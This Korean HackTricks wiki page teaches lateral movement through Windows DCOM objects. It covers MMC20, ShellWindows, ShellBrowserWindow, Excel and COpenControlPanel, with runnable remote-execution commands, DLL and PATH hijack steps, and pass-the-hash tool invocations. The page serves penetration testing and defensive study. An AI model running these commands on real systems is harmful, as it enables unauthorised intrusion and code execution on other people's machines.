# DCOM Exec

{{#include ../../banners/hacktricks-training.md}}

DCOM을 통한 측면 이동은 서비스를 만들거나 예약 작업을 생성하는 대신 RPC/DCOM을 통해 노출된 기존 COM 서버를 재사용하므로 매력적인 방법입니다. 실제로는 초기 연결이 보통 TCP/135에서 시작된 다음 동적으로 할당된 높은 RPC 포트로 이동합니다.

## <span class="translation-source-anchor" id="prerequisites--gotchas"></span>사전 요구 사항 및 유의 사항

- 일반적으로 대상에 대한 로컬 관리자 권한이 필요하며, 원격 COM 서버에서 원격 시작/활성화를 허용해야 합니다.
- **2023년 3월 14일**부터 Microsoft는 지원되는 시스템에 DCOM 강화 기능을 적용합니다. 낮은 활성화 인증 수준을 요청하는 구형 클라이언트는 최소한 `RPC_C_AUTHN_LEVEL_PKT_INTEGRITY` 수준으로 협상하지 않으면 실패할 수 있습니다. 최신 Windows 클라이언트는 보통 자동으로 인증 수준이 높아지므로 현재 도구는 대개 계속 작동합니다.<sup>[[3]](#references)</sup>
- 수동 또는 스크립트 방식의 DCOM 실행에는 일반적으로 TCP/135와 대상의 동적 RPC 포트 범위가 필요합니다. Impacket의 `dcomexec.py`를 사용하면서 명령 출력을 받으려면 보통 `ADMIN$` (또는 읽기/쓰기가 가능한 다른 공유)에 대한 SMB 액세스도 필요합니다.
- RPC/DCOM은 작동하지만 SMB가 차단된 경우에도 `dcomexec.py -nooutput`을 사용하면 결과를 확인할 수 없는 실행에 유용합니다.

빠른 확인:

```bash
# Enumerate registered DCOM applications
Get-CimInstance Win32_DCOMApplication | Select-Object AppID, Name

# Useful to inspect firewall/RPC issues
Test-NetConnection -ComputerName 10.10.10.10 -Port 135
```

## MMC20.Application

이 기법에 대한 자세한 내용은 [MMC20.Application 관련 원문 게시물](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/)을 참조하세요.<sup>[[1]](#references)</sup>

분산 구성 요소 개체 모델(DCOM) 개체는 개체와 네트워크 기반으로 상호 작용할 수 있는 흥미로운 기능을 제공합니다. Microsoft는 DCOM과 구성 요소 개체 모델(COM)에 관한 포괄적인 문서를 제공합니다. DCOM 관련 내용은 [여기](https://msdn.microsoft.com/en-us/library/cc226801.aspx)에서, COM 관련 내용은 [여기](<https://msdn.microsoft.com/en-us/library/windows/desktop/ms694363(v=vs.85).aspx>)에서 확인할 수 있습니다. PowerShell 명령을 사용하면 DCOM 애플리케이션 목록을 가져올 수 있습니다.

```bash
Get-CimInstance Win32_DCOMApplication
```

COM 개체인 [MMC 애플리케이션 클래스(MMC20.Application)](https://technet.microsoft.com/en-us/library/cc181199.aspx)를 사용하면 MMC 스냅인 작업을 스크립트로 작성할 수 있습니다. 특히 이 개체에는 `Document.ActiveView` 아래에 `ExecuteShellCommand` 메서드가 있습니다. 이 메서드에 대한 자세한 내용은 [여기](<https://msdn.microsoft.com/en-us/library/aa815396(v=vs.85).aspx>)에서 확인할 수 있습니다. 실행 중인지 확인하세요:<sup>[[6]](#references)</sup>

이 기능을 사용하면 DCOM 애플리케이션을 통해 네트워크상에서 명령을 실행할 수 있습니다. 관리자 권한으로 원격 DCOM과 상호 작용하려면 PowerShell을 다음과 같이 사용할 수 있습니다.

```bash
[activator]::CreateInstance([type]::GetTypeFromProgID("<DCOM_ProgID>", "<IP_Address>"))
```

이 명령은 DCOM 애플리케이션에 연결하고 COM 개체의 인스턴스를 반환합니다. 그런 다음 ExecuteShellCommand 메서드를 호출하여 원격 호스트에서 프로세스를 실행할 수 있습니다. 과정은 다음과 같습니다.

메서드 확인:

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.10.10"))
$com.Document.ActiveView | Get-Member
```

RCE 얻기:

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.10.10"))
$com.Document.ActiveView.ExecuteShellCommand(
    "cmd.exe",
    $null,
    "/c powershell -NoP -W Hidden -Enc <B64>",
    "7"
)
```

마지막 인수는 창 스타일입니다. `7`은 창을 최소화된 상태로 유지합니다. 실제로 MMC 기반 실행은 원격 `mmc.exe` 프로세스가 페이로드를 시작하는 경우가 많으며, 이는 아래에서 설명하는 Explorer 기반 개체와 다릅니다.

## <span class="translation-source-anchor" id="shellwindows--shellbrowserwindow"></span>ShellWindows 및 ShellBrowserWindow

**이 기법에 대한 자세한 내용은 원문 게시물을 확인하세요 [https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)**<sup>[[2]](#references)</sup>

**MMC20.Application** 개체에는 애플리케이션별 `LaunchPermission` 값이 없는 것으로 확인되었습니다.<sup>[[2]](#references)</sup> 이것만으로 액세스 권한이 부여되는 것은 아닙니다. COM은 해당되는 경우 컴퓨터의 `DefaultLaunchPermission` ACL과 컴퓨터 전체의 시작/액세스 제한을 확인합니다.<sup>[[9]](#references)[[10]](#references)</sup> 자세한 내용은 관련 토론을 [여기](https://twitter.com/tiraniddo/status/817532039771525120)에서 확인할 수 있으며, 명시적인 Launch Permission이 없는 개체를 필터링하기 위해 [@tiraniddo](https://twitter.com/tiraniddo)의 OleView .NET을 사용하는 것을 권장합니다.

`ShellBrowserWindow`와 `ShellWindows`라는 두 개체는 명시적인 Launch Permissions가 없다는 점에서 주목받았습니다.<sup>[[2]](#references)</sup> `HKCR:\AppID\{guid}` 아래에 `LaunchPermission` 값이 없다는 것은 애플리케이션별 시작 ACL이 없다는 뜻입니다. 원격 활성화가 제한 없이 허용된다는 **뜻은 아닙니다** .<sup>[[9]](#references)[[10]](#references)</sup>

`MMC20.Application`과 비교하면, 이 개체들은 명령이 원격 호스트에서 `mmc.exe` 대신 `explorer.exe`의 자식 프로세스로 실행되는 경우가 많아 OPSEC 측면에서 흔적이 덜 남습니다.

### ShellWindows

ProgID가 없는 `ShellWindows`의 경우, .NET 메서드인 `Type.GetTypeFromCLSID`와 `Activator.CreateInstance`를 사용하면 CLSID로 개체를 인스턴스화할 수 있습니다. 이 과정에서는 OleView .NET을 사용해 `ShellWindows`의 CLSID를 가져옵니다. 인스턴스화한 뒤에는 `WindowsShell.Item` 메서드를 통해 상호 작용하여 `Document.Application.ShellExecute`와 같은 메서드를 호출할 수 있습니다.<sup>[[2]](#references)</sup>

개체를 인스턴스화하고 원격으로 명령을 실행하는 PowerShell 명령 예시는 다음과 같습니다.

```bash
# Example
$com = [Type]::GetTypeFromCLSID("<clsid>", "<IP>")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.Item()
$item.Document.Application.ShellExecute("cmd.exe", "/c calc.exe", "c:\windows\system32", $null, 0)
```

### ShellBrowserWindow

`ShellBrowserWindow`도 비슷하지만, CLSID를 통해 직접 인스턴스화한 다음 `Document.Application.ShellExecute`를 사용할 수 있습니다.

```bash
$com = [Type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880", "10.10.10.10")
$obj = [System.Activator]::CreateInstance($com)
$obj.Document.Application.ShellExecute(
    "cmd.exe",
    "/c whoami > C:\\Windows\\Temp\\dcom.txt",
    "C:\\Windows\\System32",
    $null,
    0
)
```

### <span class="translation-source-anchor" id="lateral-movement-with-excel-dcom-objects"></span>Excel DCOM 개체를 이용한 측면 이동

DCOM Excel 개체를 악용하면 측면 이동을 수행할 수 있습니다. 자세한 내용은 DCOM을 통해 Excel DDE를 활용해 측면 이동을 수행하는 방법에 대한 [Cybereason 블로그의 글](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom)을 참고하세요.<sup>[[5]](#references)</sup>

Empire 프로젝트는 DCOM 개체를 조작해 Excel을 이용한 원격 코드 실행(RCE)을 보여 주는 PowerShell 스크립트를 제공합니다. Excel을 악용해 RCE를 수행하는 다양한 방법을 보여 주는 스크립트 일부가 [Empire의 GitHub 저장소](https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1)에 공개되어 있습니다.

```bash
# Detection of Office version
elseif ($Method -Match "DetectOffice") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $isx64 = [boolean]$obj.Application.ProductCode[21]
    Write-Host  $(If ($isx64) {"Office x64 detected"} Else {"Office x86 detected"})
}
# Registration of an XLL
elseif ($Method -Match "RegisterXLL") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $obj.Application.RegisterXLL("$DllPath")
}
# Execution of a command via Excel DDE
elseif ($Method -Match "ExcelDDE") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $Obj.DisplayAlerts = $false
    $Obj.DDEInitiate("cmd", "/c $Command")
}
```

최근 연구에서는 `Excel.Application`의 `ActivateMicrosoftApp()` 메서드를 활용하는 방법으로 이 분야를 확장했습니다. 핵심은 Excel이 시스템 `PATH`에서 FoxPro, Schedule Plus 또는 Project와 같은 레거시 Microsoft 애플리케이션을 검색해 실행할 수 있다는 점입니다. 공격자가 대상의 `PATH`에 포함된 쓰기 가능한 위치에 해당 이름 중 하나로 페이로드를 둘 수 있다면, Excel이 이를 실행합니다.<sup>[[4]](#references)</sup>

이 변형 기법의 요구 사항:

- 대상 시스템의 로컬 관리자 권한
- 대상에 Excel이 설치되어 있음
- 대상의 쓰기 가능한 디렉터리에 페이로드를 기록할 수 있음(`PATH`)

FoxPro 조회(`FOXPROW.exe`)를 악용하는 실제 예:

```bash
copy C:\Windows\System32\calc.exe \\192.168.52.100\c$\Users\victim\AppData\Local\Microsoft\WindowsApps\FOXPROW.exe
$com = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("Excel.Application", "192.168.52.100"))
$com.ActivateMicrosoftApp("5")
```

공격 호스트에 로컬 `Excel.Application` ProgID가 등록되어 있지 않으면 CLSID를 사용해 원격 개체를 인스턴스화합니다:

```bash
$com = [System.Activator]::CreateInstance([type]::GetTypeFromCLSID("00020812-0000-0000-C000-000000000046", "192.168.52.100"))
$com.Application.ActivateMicrosoftApp("5")
```

실제 악용 사례에서 확인된 값:

- `5` -> `FOXPROW.exe`
- `6` -> `WINPROJ.exe`
- `7` -> `SCHDPLUS.exe`

### <span class="translation-source-anchor" id="copencontrolpanel--loading-a-registered-control-panel-dll"></span>COpenControlPanel — 등록된 제어판 DLL 로드

`COpenControlPanel` 클래스(CLSID `{06622D85-6856-4460-8DE1-A81921B41C4B}`)는 `IOpenControlPanel`(IID `{D11AD862-66DE-4DF4-BF6C-1F5621996AF1}`)을 노출합니다. 해당 클래스의 `Open()` 메서드는 `Control Panel\Cpls` 키에 등록된 제어판 DLL을 원격 `dllhost.exe`가 로드하도록 합니다. 테스트한 시스템에서 이 클래스에는 명시적인 시작/액세스 권한이 없으므로 기본 DCOM 정책을 상속합니다(일반적으로 원격 활성화에는 관리자 권한이 필요함). 임의의 항목 이름만으로도 `Open()`이 등록된 DLL을 처리하게 할 수 있습니다. 페이로드에 `.cpl` 확장자는 필요하지 않지만, 올바른 아키텍처의 유효한 DLL이어야 합니다.<sup>[[7]](#references)</sup>

이 기법은 명령만으로 실행하는 방식이 아니라 **준비 후 트리거**하는 방식입니다. 먼저 DLL을 대상에 복사하고 해당 DLL을 가리키는 `REG_EXPAND_SZ` 값을 만든 다음, DCOM을 통해 개체를 활성화합니다. 예를 들어 관리자 권한의 Windows 환경에서:<sup>[[7]](#references)</sup>

```cmd
copy payload.dll \\target\C$\Windows\Temp\panel.dll
reg.exe add "\\target\HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls" /v Updater /t REG_EXPAND_SZ /d "C:\Windows\Temp\panel.dll" /f
```

공개 클라이언트인 [CPLDCOMTrigger](https://github.com/klsecservices/CPLDCOMTrigger)는 Impacket을 사용해 문서화되지 않은 DCOM 호출을 구현합니다. 임의의 제어판 항목 이름을 지정하면 충분합니다. 클라이언트가 RPC 오류를 보고하더라도 `dllhost.exe`가 DLL을 로드했을 수 있습니다.<sup>[[8]](#references)</sup>

```bash
git clone https://github.com/klsecservices/CPLDCOMTrigger
cd CPLDCOMTrigger
python3 CPLTrig.py 'DOMAIN/user:password@target' -cpl random

# Pass-the-hash and Kerberos are also implemented
python3 CPLTrig.py 'DOMAIN/user@target' -hashes ':NTHASH' -cpl random
python3 CPLTrig.py 'DOMAIN/user@target.domain.local' -aesKey AES_KEY_HEX -dc-ip 10.10.10.10 -cpl random
```

실제로 이 경로를 사용하려면 파일 쓰기 채널과 원격 레지스트리 액세스도 필요하므로 `MMC20`/`ShellWindows`보다 흔적이 더 많이 남습니다. 나중에 제어판을 열 때 동일한 항목이 다시 로드될 수 있으므로 지속성 부작용이 발생합니다. 실행 후 해당 값을 제거하고, 예상치 못한 `Control Panel\Cpls` 값과 `dllhost.exe`의 비정상적인 DLL 로드를 함께 찾아보세요.<sup>[[7]](#references)</sup>

```cmd
reg.exe delete "\\target\HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls" /v Updater /f
del \\target\C$\Windows\Temp\panel.dll
```

### <span class="translation-source-anchor" id="automation-tools-for-lateral-movement"></span>측면 이동 자동화 도구

이러한 기법을 자동화하는 데 사용할 수 있는 두 가지 도구:

- **Invoke-DCOM.ps1**: 원격 컴퓨터에서 코드를 실행하는 여러 메서드의 호출을 간소화하는 Empire 프로젝트의 PowerShell 스크립트입니다. 이 스크립트는 Empire GitHub 리포지토리에서 확인할 수 있습니다.

- **SharpLateral**: 원격으로 코드를 실행하도록 설계된 도구이며, 다음 명령을 사용해 실행할 수 있습니다:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

- [SharpMove](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=dcom computername=remote.host.local command="C:\windows\temp\payload.exe\" method=ShellBrowserWindow amsi=true
```

## <span class="translation-source-anchor" id="automatic-tools"></span>자동화 도구

- PowerShell 스크립트 [**Invoke-DCOM.ps1**](https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1)을 사용하면 주석으로 설명된 모든 원격 코드 실행 방식을 간편하게 호출할 수 있습니다.
- Impacket의 `dcomexec.py`를 사용하면 DCOM을 통해 원격 시스템에서 명령을 실행할 수 있습니다. 현재 빌드는 `ShellWindows`, `ShellBrowserWindow`, `MMC20`을 지원하며, 기본값은 `ShellWindows`입니다.

```bash
dcomexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c whoami"

# Pick the object explicitly
dcomexec.py -object MMC20 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c whoami"

# Blind execution when SMB/output retrieval is not available
dcomexec.py -object ShellBrowserWindow -nooutput 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c calc.exe"
```

- [**SharpLateral**](https://github.com/mertdas/SharpLateral)도 사용할 수 있습니다:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

- [**SharpMove**](https://github.com/0xthirteen/SharpMove)를 사용할 수도 있습니다

```bash
SharpMove.exe action=dcom computername=remote.host.local command="C:\windows\temp\payload.exe\" method=ShellBrowserWindow amsi=true
```





## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [MMC20.Application COM 개체를 사용한 측면 이동](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/)
- [2] [DCOM을 통한 측면 이동: 2라운드](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)
- [3] [KB5004442—Windows DCOM 서버 보안 기능 우회(CVE-2021-26414)에 대한 변경 사항 관리](https://support.microsoft.com/en-us/topic/kb5004442-manage-changes-for-windows-dcom-server-security-feature-bypass-cve-2021-26414-f1400b52-c141-43d2-941e-37ed901c769c)
- [4] [측면 이동: DCOM Excel 애플리케이션의 강력한 기능 악용](https://specterops.io/blog/2023/10/30/lateral-movement-abuse-the-power-of-dcom-excel-application/)
- [5] [DCOM을 통한 측면 이동에 Excel DDE 활용](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom)
- [6] [technet.microsoft.com - MMC 애플리케이션 클래스(MMC20.Application)](https://technet.microsoft.com/en-us/library/cc181199.aspx)
- [7] [원격 명령 실행에 DCOM 개체 사용](https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/)
- [8] [CPLDCOMTrigger](https://github.com/klsecservices/CPLDCOMTrigger)
- [9] [DefaultLaunchPermission - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/com/defaultlaunchpermission)
- [10] [MS-DCOM: 부록 B, 제품 동작 - Microsoft Learn](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dcom/acc42954-4073-4f05-b850-efd562022077)
{{#include ../../banners/hacktricks-training.md}}
